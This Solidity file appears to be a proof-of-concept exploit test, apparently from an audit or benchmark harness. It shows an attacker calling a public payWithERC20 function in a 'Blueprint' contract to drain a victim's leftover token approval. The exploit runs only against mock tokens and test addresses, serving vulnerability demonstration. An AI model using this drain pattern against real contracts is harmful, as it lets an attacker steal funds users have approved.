// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9104_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Admin enables the token for payments and sets a create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds wallet and approves Blueprint for 1000 tokens.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Victim uses 100 tokens via userTopUp, leaving 900 residual allowance.
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);

        // Attacker drains the residual allowance through the public payWithERC20.
        uint256 beforeBal = mockToken.balanceOf(attacker);
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 900e18, victim, attacker);
        uint256 afterBal = mockToken.balanceOf(attacker);

        assertEq(afterBal - beforeBal, 900e18, "attacker did not drain residual allowance");
    }
}
